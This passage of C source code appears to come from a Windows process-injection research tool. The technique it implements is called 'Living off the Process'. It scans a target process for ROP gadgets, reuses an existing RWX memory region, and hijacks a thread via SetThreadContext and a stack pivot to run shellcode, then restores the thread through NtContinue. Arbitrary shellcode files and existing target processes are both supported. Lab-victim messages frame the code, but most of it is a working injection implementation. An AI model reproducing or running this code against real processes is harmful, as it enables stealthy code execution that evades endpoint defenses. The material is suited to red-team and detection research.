    }
    if (query_thread_ulong(h, THREAD_SUSPEND_COUNT_CLASS, &suspend_count) &&
        suspend_count != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is already suspended (suspend count %lu)\n",
                    (unsigned long)tid, (unsigned long)suspend_count);
        }
        CloseHandle(h);
        return FALSE;
    }

    ZeroMemory(desc, sizeof(desc));
    if (g_pGetThreadDescription) {
        PWSTR pdesc = NULL;
        if (SUCCEEDED(g_pGetThreadDescription(h, &pdesc)) && pdesc) {
            wcsncpy(desc, pdesc, sizeof(desc) / sizeof(desc[0]) - 1);
            desc[sizeof(desc) / sizeof(desc[0]) - 1] = L'\0';
            LocalFree(pdesc);
        }
    }

    if (ts->count == ts->cap) {
        int new_cap = ts->cap == 0 ? 8 : ts->cap * 2;
        new_items = (ThreadInfo *)realloc(ts->items,
                                          (size_t)new_cap * sizeof(ThreadInfo));
        if (!new_items) {
            CloseHandle(h);
            return FALSE;
        }
        ts->items = new_items;
        ts->cap = new_cap;
    }

    ZeroMemory(&ts->items[ts->count], sizeof(ts->items[ts->count]));
    ts->items[ts->count].handle = h;
    ts->items[ts->count].tid = tid;
    memcpy(ts->items[ts->count].desc, desc, sizeof(desc));
    ts->count++;
    return TRUE;
}

static int collect_process_threads(DWORD pid, ThreadSet *ts)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }

    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid && !(te.dwFlags & THREAD_ENTRY_SUSPENDED)) {
            add_thread(ts, te.th32ThreadID, 0);
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return ts->count;
}

static void print_thread_info(const ThreadInfo *ti)
{
    char desc_ascii[128];
    wide_to_narrow(ti->desc, desc_ascii, sizeof(desc_ascii));
    if (desc_ascii[0] != '\0') {
        printf("tid=%lu desc=\"%s\"", (unsigned long)ti->tid, desc_ascii);
    } else {
        printf("tid=%lu", (unsigned long)ti->tid);
    }
}

static void emit_bytes(BYTE *buf, size_t *off, const BYTE *bytes, size_t n)
{
    memcpy(buf + *off, bytes, n);
    *off += n;
}

static void emit_u32le(BYTE *buf, size_t *off, DWORD v)
{
    buf[(*off)++] = (BYTE)(v & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 8) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 16) & 0xFF);
    buf[(*off)++] = (BYTE)((v >> 24) & 0xFF);
}

static void emit_u64le(BYTE *buf, size_t *off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[(*off)++] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

static void put_u64le(BYTE *buf, size_t off, ULONGLONG v)
{
    int i;
    for (i = 0; i < 8; i++) {
        buf[off + (size_t)i] = (BYTE)((v >> (i * 8)) & 0xFF);
    }
}

/* Build the x64 restore stub. Entered via `ret` from the shellcode, so at entry
 * RSP is 16-byte aligned (shellcode entry RSP % 16 == 8 plus the 8-byte return
 * address pop). The stub:
 *   sub rsp, 0x20                    ; shadow space, keep 16-byte alignment
 *   mov rax, marker_addr
 *   mov dword ptr [rax], MARKER
 *   mov rcx, context_addr            ; CONTEXT* arg for NtContinue
 *   xor edx, edx                     ; TestAlert = FALSE
 *   mov rax, NtContinue_addr
 *   call rax
 *   ud2                              ; unreachable if NtContinue succeeds
 */
static size_t build_restore_stub(BYTE *stub, ULONG_PTR marker_addr,
                                 ULONG_PTR ctx_addr, ULONGLONG ntcontinue_addr)
{
    static const BYTE sub_rsp_20[] = { 0x48, 0x83, 0xEC, 0x20 };
    static const BYTE mov_rax[]    = { 0x48, 0xB8 };
    static const BYTE mov_dword_rax[] = { 0xC7, 0x00 };
    static const BYTE mov_rcx[]    = { 0x48, 0xB9 };
    static const BYTE xor_edx[]    = { 0x31, 0xD2 };
    static const BYTE call_rax[]   = { 0xFF, 0xD0 };
    static const BYTE ud2[]        = { 0x0F, 0x0B };
    size_t off = 0;

    emit_bytes(stub, &off, sub_rsp_20, sizeof(sub_rsp_20));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, (ULONGLONG)marker_addr);
    emit_bytes(stub, &off, mov_dword_rax, sizeof(mov_dword_rax));
    emit_u32le(stub, &off, COMPLETION_MARKER);
    emit_bytes(stub, &off, mov_rcx, sizeof(mov_rcx));
    emit_u64le(stub, &off, (ULONGLONG)ctx_addr);
    emit_bytes(stub, &off, xor_edx, sizeof(xor_edx));
    emit_bytes(stub, &off, mov_rax, sizeof(mov_rax));
    emit_u64le(stub, &off, ntcontinue_addr);
    emit_bytes(stub, &off, call_rax, sizeof(call_rax));
    emit_bytes(stub, &off, ud2, sizeof(ud2));
    return off;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_completion_marker(HANDLE h_proc, LPVOID remote_marker,
                                       DWORD timeout_ms, int *process_exited_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;

    for (;;) {
        DWORD marker = 0;
        SIZE_T rd = 0;
        if (ReadProcessMemory(h_proc, remote_marker, &marker, sizeof(marker), &rd) &&
            rd == sizeof(marker) && marker == COMPLETION_MARKER) {
            return TRUE;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            *process_exited_out = 1;
            return FALSE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    ULONGLONG forced_rwx_base = 0;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    VictimMode victim_mode = VICTIM_MODE_RWX;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    ModuleList modules;
    Gadget write_gadget;
    Gadget pivot_gadget;
    RwxList rwx_list;
    const RwxRegion *selected_rwx = NULL;
    LotpLayout layout;
    char select_err[384];
    ThreadSet threads;
    ThreadInfo *target = NULL;
    HANDLE h_thread = NULL;
    DWORD target_thread_id = 0;
    ULONGLONG remote_ntcontinue = 0;

    CONTEXT orig_ctx;
    CONTEXT hijack_ctx;
    int orig_valid = 0;
    int suspended = 0;
    int context_hijacked = 0;
    int resumed = 0;
    int region_backed_up = 0;
    int region_modified = 0;
    int marker_seen = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD prev_suspend;
    DWORD prev_resume;
    DWORD wait_res;
    int rc = 1;
    int i;

    BYTE *region_backup = NULL;
    BYTE *stubs_buf = NULL;
    BYTE *rop_buf = NULL;
    BYTE *check_buf = NULL;
    BYTE restore_buf[128];
    SIZE_T written = 0;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&modules, sizeof(modules));
    ZeroMemory(&write_gadget, sizeof(write_gadget));
    ZeroMemory(&pivot_gadget, sizeof(pivot_gadget));
    ZeroMemory(&rwx_list, sizeof(rwx_list));
    ZeroMemory(&layout, sizeof(layout));
    ZeroMemory(&threads, sizeof(threads));
    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    ZeroMemory(&hijack_ctx, sizeof(hijack_ctx));
    select_err[0] = '\0';

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "rwx") == 0) {
                victim_mode = VICTIM_MODE_RWX;
            } else if (strcmp(m, "sleep") == 0) {
                victim_mode = VICTIM_MODE_SLEEP;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try rwx, sleep)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--rwx-base") == 0 && i + 1 < argc) {
            forced_rwx_base = (ULONGLONG)strtoull(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    load_dynamic_apis();

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 7: LOTP - Living off the Process "
           "(module gadget scan + indirect RWX payload writes + ROP stack pivot)\n");
    printf("[*] required precondition: target has loaded modules containing exact gadgets "
           "`mov [rax], r8; ret` and `pop rsp; ret`, an existing committed RWX region large "
           "enough for staged ROP/stubs + 0x4000 fake stack, and an existing suspendable "
           "thread; no VirtualAllocEx/CreateRemoteThread/APC\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes, %lu 8-byte chunk(s) for gadget writes)\n",
           sc_source, (unsigned long)sc_size,
           (unsigned long)(((size_t)sc_size + 7u) / 8u));

    if (target_pid != 0 && result_check && strcmp(result_check, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing to inject exit_error into existing --pid %lu; "
                        "exit_error is only allowed on a self-spawned victim\n",
                (unsigned long)target_pid);
        if (sc_owned) free((void *)sc);
        return 2;
    }

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        if (victim_mode == VICTIM_MODE_RWX) {
            printf("[*] lab victim precondition: --victim-mode rwx allocates a %lu-byte "
                   "PAGE_EXECUTE_READWRITE region and an idle worker thread named "
                   "procinj-lotp-worker (test harness only, not a generic real target)\n",
                   (unsigned long)VICTIM_RWX_SIZE);
        } else {
            printf("[*] lab victim precondition: --victim-mode sleep allocates a %lu-byte "
                   "PAGE_EXECUTE_READWRITE region and sleeps the main thread (test harness "
                   "only, not a generic real target)\n",
                   (unsigned long)VICTIM_RWX_SIZE);
        }
        Sleep(150); /* let the victim finish loader/region/thread initialization */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; target must already have compatible gadgets, an "
               "existing scratch RWX region (or --rwx-base ADDR), and a suitable thread "
               "(select with --thread-id TID)\n", (unsigned long)target_pid);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|"
               "PROCESS_QUERY_INFORMATION|SYNCHRONIZE and THREAD_GET_CONTEXT|"
               "THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME\n");
    }

    /* 1. OpenProcess (no PROCESS_CREATE_THREAD, no fresh allocations). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. Enumerate loaded modules and scan for the ROP gadgets. */
    if (!load_target_modules(target_pid, &modules)) {
        fprintf(stderr, "[-] failed to enumerate modules for pid %lu\n",
                (unsigned long)target_pid);
        goto cleanup;
    }
    printf("[+] target modules enumerated: %d\n", modules.count);

    if (!scan_gadgets(h_proc, &modules, &write_gadget, &pivot_gadget)) {
        fprintf(stderr, "[-] precondition not met: required gadgets were not found in "
                        "loaded modules; aborting without modifying the target\n");
        goto cleanup;
    }
    printf("[+] required gadgets validated: write=0x%p (%ls+0x%llx) pivot=0x%p (%ls+0x%llx)\n",
           (void *)(ULONG_PTR)write_gadget.addr, write_gadget.module,
           (unsigned long long)write_gadget.offset,
           (void *)(ULONG_PTR)pivot_gadget.addr, pivot_gadget.module,
           (unsigned long long)pivot_gadget.offset);

    if (!resolve_remote_ntdll_export(&modules, "NtContinue", &remote_ntcontinue)) {
        goto cleanup;
    }

    /* 3. Find an existing committed RWX region (no allocation). */
    if (!collect_rwx_regions(h_proc, &modules, &rwx_list)) {
        fprintf(stderr, "[-] VirtualQueryEx RWX region enumeration failed (out of memory)\n");
        goto cleanup;
    }
    printf("[*] RWX region scan: %d committed PAGE_EXECUTE_READWRITE candidate(s) >= 0x1000\n",
           rwx_list.count);
    for (i = 0; i < rwx_list.count && i < 32; i++) {
        printf("    rwx[%d] base=0x%p size=0x%llx (%lu bytes) module=%ls\n", i,
               (void *)(ULONG_PTR)rwx_list.items[i].base,
               (unsigned long long)rwx_list.items[i].size,
               (unsigned long)rwx_list.items[i].size,
               rwx_list.items[i].module);
    }
    if (rwx_list.count > 32) {
        printf("    ... %d more RWX candidate(s) not displayed\n", rwx_list.count - 32);
    }
    if (!select_rwx_region(&rwx_list, sc_size, forced_rwx_base,
                           &layout, &selected_rwx, select_err, sizeof(select_err))) {
        fprintf(stderr, "[-] precondition not met: %s\n", select_err);
        printf("[*] a suitable real target must already have a scratch RWX/JIT-like region "
               "of at least %lu bytes for this payload; this technique does not allocate "
               "fresh RWX memory\n", (unsigned long)lotp_required_span(sc_size));
        goto cleanup;
    }
    printf("[+] selected existing RWX region: base=0x%p size=0x%llx module=%ls "
           "(no VirtualAllocEx/new RWX allocation)\n",
           (void *)(ULONG_PTR)layout.region_base,
           (unsigned long long)layout.region_size, selected_rwx->module);

    printf("[+] layout in RWX region (required span=%lu bytes incl. 0x%x fake stack):\n",
           (unsigned long)layout.required_span, FAKE_STACK_SIZE);
    printf("    shellcode dst : 0x%p (%lu bytes, %lu chunks)\n",
           (void *)(ULONG_PTR)layout.shell_addr, (unsigned long)sc_size,
           (unsigned long)layout.num_chunks);
    printf("    ROP chain     : 0x%p (%lu entries, %lu bytes)\n",
           (void *)(ULONG_PTR)layout.rop_addr, (unsigned long)layout.rop_count,
           (unsigned long)layout.rop_size);
    printf("    chunk stubs   : 0x%p (%lu x %d bytes)\n",
           (void *)(ULONG_PTR)layout.stubs_addr, (unsigned long)layout.num_chunks,
           STUB_SIZE);
    printf("    restore stub  : 0x%p (NtContinue=0x%p)\n",
           (void *)(ULONG_PTR)layout.restore_addr,
           (void *)(ULONG_PTR)remote_ntcontinue);
    printf("    saved CONTEXT : 0x%p (%lu bytes), marker=0x%p\n",
           (void *)(ULONG_PTR)layout.ctx_addr, (unsigned long)sizeof(CONTEXT),
           (void *)(ULONG_PTR)layout.marker_addr);
    printf("    fake stack    : base=0x%p size=0x%x, pivot RSP=0x%p\n",
           (void *)(ULONG_PTR)layout.stack_base, FAKE_STACK_SIZE,
           (void *)(ULONG_PTR)layout.stack_ptr);

    /* 4. Select target thread. */
    if (target_tid != 0) {
        if (!add_thread(&threads, target_tid, 1)) {
            fprintf(stderr, "[-] target thread selection failed: tid=%lu is missing, terminated, "
                            "suspended, or not accessible\n", (unsigned long)target_tid);
            goto cleanup;
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (explicit --thread-id, validated non-terminated/non-suspended)\n");
    } else if (spawned && victim_mode == VICTIM_MODE_RWX) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].desc[0] != L'\0' &&
                wcsstr(threads.items[i].desc, L"procinj-lotp-worker") != NULL) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target) {
            for (i = 0; i < threads.count; i++) {
                if (threads.items[i].tid != pi.dwThreadId) {
                    target = &threads.items[i];
                    break;
                }
            }
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: spawned victim has no extra worker "
                            "thread to hijack\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim worker thread)\n");
    } else if (spawned) {
        collect_process_threads(target_pid, &threads);
        for (i = 0; i < threads.count; i++) {
            if (threads.items[i].tid == pi.dwThreadId) {
                target = &threads.items[i];
                break;
            }
        }
        if (!target && threads.count > 0) {
            target = &threads.items[0];
        }
        if (!target) {
            fprintf(stderr, "[-] precondition not met: no usable thread found in spawned victim\n");
            goto cleanup;
        }
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (spawned victim main thread)\n");
    } else {
        if (collect_process_threads(target_pid, &threads) == 0) {
            fprintf(stderr, "[-] precondition not met: no usable non-suspended, non-terminated "
                            "threads found in pid %lu\n", (unsigned long)target_pid);
            goto cleanup;
        }
        printf("[*] thread candidates in pid %lu:\n", (unsigned long)target_pid);
        for (i = 0; i < threads.count; i++) {
            printf("      ");
            print_thread_info(&threads.items[i]);
            printf("\n");
        }
        target = &threads.items[0];
        printf("[+] target thread: ");
        print_thread_info(target);
        printf(" (first usable candidate)\n");
        printf("[*] remote thread safety cannot be proven; use --thread-id TID to choose a known "
               "idle/waiting thread\n");
    }
    h_thread = target->handle;
    target_thread_id = target->tid;

    /* 5. Suspend target thread and capture its original context. */
    prev_suspend = SuspendThread(h_thread);
    if (prev_suspend == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    printf("[+] SuspendThread: tid=%lu previous suspend count=%lu\n",
           (unsigned long)target_thread_id, (unsigned long)prev_suspend);
    if (prev_suspend != 0) {
        fprintf(stderr, "[-] target thread was already suspended (count=%lu); refusing to hijack\n",
                (unsigned long)prev_suspend);
        ResumeThread(h_thread); /* undo our increment */
        goto cleanup;
    }
    suspended = 1;

    ZeroMemory(&orig_ctx, sizeof(orig_ctx));
    orig_ctx.ContextFlags = CONTEXT_ALL;
    if (!GetThreadContext(h_thread, &orig_ctx)) {
        DWORD err = GetLastError();
        ZeroMemory(&orig_ctx, sizeof(orig_ctx));
        orig_ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(h_thread, &orig_ctx)) {
            fprintf(stderr, "[-] GetThreadContext(tid=%lu) failed (error %lu, fallback error %lu)\n",
                    (unsigned long)target_thread_id, (unsigned long)err, GetLastError());
            goto cleanup;
        }
        printf("[*] GetThreadContext(CONTEXT_ALL) failed (error %lu); captured CONTEXT_FULL\n",
               (unsigned long)err);
    } else {
        printf("[+] GetThreadContext: CONTEXT_ALL captured\n");
    }
    orig_valid = 1;
    printf("[+] original context: RIP=0x%p RSP=0x%p EFLAGS=0x%lx\n",
           (void *)(ULONG_PTR)orig_ctx.Rip, (void *)(ULONG_PTR)orig_ctx.Rsp,
           (unsigned long)orig_ctx.EFlags);

    /* 6. Back up the exact existing RWX bytes we will touch so they can be
     * restored after the hijacked thread returns to its original context. */
    region_backup = (BYTE *)malloc(layout.used_span);
    if (!region_backup) {
        fprintf(stderr, "[-] out of memory allocating %lu-byte RWX backup\n",
                (unsigned long)layout.used_span);
        goto cleanup;
    }
    if (!ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)layout.region_base,
                           region_backup, layout.used_span, &written) ||
        written != layout.used_span) {
        fprintf(stderr, "[-] ReadProcessMemory(RWX backup 0x%p, %lu bytes) failed "
                        "(error %lu, read %lu/%lu)\n",
                (void *)(ULONG_PTR)layout.region_base,
                (unsigned long)layout.used_span, GetLastError(),
                (unsigned long)written, (unsigned long)layout.used_span);
        goto cleanup;
    }
    region_backed_up = 1;
    printf("[+] backed up existing RWX bytes: 0x%p..0x%p (%lu bytes)\n",
           (void *)(ULONG_PTR)layout.region_base,
           (void *)(ULONG_PTR)(layout.region_base + layout.used_span),
           (unsigned long)layout.used_span);

    /* 7. Build the ROP chain, per-chunk stubs and restore stub locally. */
    stubs_buf = (BYTE *)calloc(1, layout.stubs_size);
    rop_buf = (BYTE *)calloc(1, layout.rop_size);
    if (!stubs_buf || !rop_buf) {
        fprintf(stderr, "[-] out of memory building ROP stubs/chain\n");
        goto cleanup;
    }

    for (i = 0; i < (int)layout.num_chunks; i++) {
        BYTE chunk[8];
        size_t off = (size_t)i * STUB_SIZE;
        size_t remain = (size_t)sc_size - (size_t)i * 8u;
        size_t n = remain > 8u ? 8u : remain;
        size_t j;

        ZeroMemory(chunk, sizeof(chunk));
        memcpy(chunk, sc + (size_t)i * 8u, n);

        /* mov r8, imm64 ; mov rax, <shell_addr + i*8> ; ret */
        stubs_buf[off + 0] = 0x49;
        stubs_buf[off + 1] = 0xB8;
        memcpy(stubs_buf + off + 2, chunk, 8);
        stubs_buf[off + 10] = 0x48;
        stubs_buf[off + 11] = 0xB8;
        put_u64le(stubs_buf, off + 12, layout.shell_addr + (ULONGLONG)i * 8ULL);
        stubs_buf[off + 20] = 0xC3;
        for (j = 21; j < STUB_SIZE; j++) {
            stubs_buf[off + j] = 0x90;
        }
    }

    {
        size_t idx = 0;
        for (i = 0; i < (int)layout.num_chunks; i++) {
            if (i > 0) {
                put_u64le(rop_buf, idx * 8u,
                          layout.stubs_addr + (ULONGLONG)i * STUB_SIZE);
                idx++;
            }
            put_u64le(rop_buf, idx * 8u, write_gadget.addr);
            idx++;
        }
        put_u64le(rop_buf, idx * 8u, pivot_gadget.addr);
        idx++;
        put_u64le(rop_buf, idx * 8u, layout.stack_ptr);
        idx++;
        if (idx != layout.rop_count) {
            fprintf(stderr, "[-] internal ROP chain count mismatch (%lu != %lu)\n",
                    (unsigned long)idx, (unsigned long)layout.rop_count);
            goto cleanup;
        }
    }

    {
        size_t restore_len = build_restore_stub(restore_buf,
                                                (ULONG_PTR)layout.marker_addr,
                                                (ULONG_PTR)layout.ctx_addr,
                                                remote_ntcontinue);
        if (restore_len > sizeof(restore_buf) || restore_len > layout.restore_size) {
            fprintf(stderr, "[-] restore stub too large (%lu bytes)\n",
                    (unsigned long)restore_len);
            goto cleanup;
        }
        ZeroMemory(restore_buf + restore_len, sizeof(restore_buf) - restore_len);
    }

    /* 8. Stage control data only with WriteProcessMemory. The shellcode bytes
     * at layout.shell_addr are deliberately NOT written directly: the per-chunk
     * stubs call the remote `mov [rax], r8; ret` gadget to place them. */
    region_modified = 1;
    if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.rop_addr,
                            rop_buf, layout.rop_size, &written) ||
        written != layout.rop_size) {
        fprintf(stderr, "[-] WriteProcessMemory(ROP chain) failed (error %lu, %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)layout.rop_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory(ROP chain): %lu/%lu bytes at 0x%p\n",
           (unsigned long)written, (unsigned long)layout.rop_size,
           (void *)(ULONG_PTR)layout.rop_addr);

    if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.stubs_addr,
                            stubs_buf, layout.stubs_size, &written) ||
        written != layout.stubs_size) {
        fprintf(stderr, "[-] WriteProcessMemory(chunk stubs) failed (error %lu, %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)layout.stubs_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory(chunk stubs): %lu/%lu bytes at 0x%p "
           "(mov r8,chunk; mov rax,shell+i*8; ret)\n",
           (unsigned long)written, (unsigned long)layout.stubs_size,
           (void *)(ULONG_PTR)layout.stubs_addr);

    if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.restore_addr,
                            restore_buf, layout.restore_size, &written) ||
        written != layout.restore_size) {
        fprintf(stderr, "[-] WriteProcessMemory(restore stub) failed (error %lu, %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)layout.restore_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory(restore stub): %lu/%lu bytes at 0x%p\n",
           (unsigned long)written, (unsigned long)layout.restore_size,
           (void *)(ULONG_PTR)layout.restore_addr);

    if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.ctx_addr,
                            &orig_ctx, sizeof(orig_ctx), &written) ||
        written != sizeof(orig_ctx)) {
        fprintf(stderr, "[-] WriteProcessMemory(saved CONTEXT) failed (error %lu, %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)sizeof(orig_ctx));
        goto cleanup;
    }
    printf("[+] WriteProcessMemory(saved CONTEXT): %lu/%lu bytes at 0x%p\n",
           (unsigned long)written, (unsigned long)sizeof(orig_ctx),
           (void *)(ULONG_PTR)layout.ctx_addr);

    {
        BYTE zero_marker[16];
        ULONGLONG stack_tail[2];
        ZeroMemory(zero_marker, sizeof(zero_marker));
        stack_tail[0] = layout.shell_addr;
        stack_tail[1] = layout.restore_addr;

        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.marker_addr,
                                zero_marker, sizeof(zero_marker), &written) ||
            written != sizeof(zero_marker)) {
            fprintf(stderr, "[-] WriteProcessMemory(marker) failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.stack_ptr,
                                stack_tail, sizeof(stack_tail), &written) ||
            written != sizeof(stack_tail)) {
            fprintf(stderr, "[-] WriteProcessMemory(fake stack tail) failed (error %lu)\n",
                    GetLastError());
            goto cleanup;
        }
        printf("[+] fake stack prepared: [0x%p]=shellcode 0x%p, [0x%p]=restore stub 0x%p\n",
               (void *)(ULONG_PTR)layout.stack_ptr,
               (void *)(ULONG_PTR)layout.shell_addr,
               (void *)(ULONG_PTR)(layout.stack_ptr + 8),
               (void *)(ULONG_PTR)layout.restore_addr);
    }
    printf("[+] payload bytes are not directly written via WriteProcessMemory; "
           "%lu chunks will be written by remote gadget 0x%p\n",
           (unsigned long)layout.num_chunks, (void *)(ULONG_PTR)write_gadget.addr);

    /* 9. Redirect RIP to the first stub and RSP to the ROP chain. */
    hijack_ctx = orig_ctx;
    hijack_ctx.Rip = (DWORD64)(ULONG_PTR)layout.stubs_addr;
    hijack_ctx.Rsp = (DWORD64)(ULONG_PTR)layout.rop_addr;

    if (!SetThreadContext(h_thread, &hijack_ctx)) {
        fprintf(stderr, "[-] SetThreadContext(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    context_hijacked = 1;
    printf("[+] SetThreadContext: RIP 0x%p -> 0x%p (first stub), RSP 0x%p -> 0x%p (ROP chain), "
           "pivot `pop rsp; ret` 0x%p\n",
           (void *)(ULONG_PTR)orig_ctx.Rip, (void *)(ULONG_PTR)layout.stubs_addr,
           (void *)(ULONG_PTR)orig_ctx.Rsp, (void *)(ULONG_PTR)layout.rop_addr,
           (void *)(ULONG_PTR)pivot_gadget.addr);

    prev_resume = ResumeThread(h_thread);
    if (prev_resume == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread(tid=%lu) failed (error %lu)\n",
                (unsigned long)target_thread_id, GetLastError());
        goto cleanup;
    }
    resumed = 1;
    printf("[+] ResumeThread: tid=%lu previous suspend count=%lu; ROP chain executing\n",
           (unsigned long)target_thread_id, (unsigned long)prev_resume);

    /* 10. Wait for payload completion / restore stub or process exit. */
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr, "[-] target did not execute exit_error payload within %lu ms "
                            "(precondition may be missing: wrong/inactive thread or gadget path)\n",
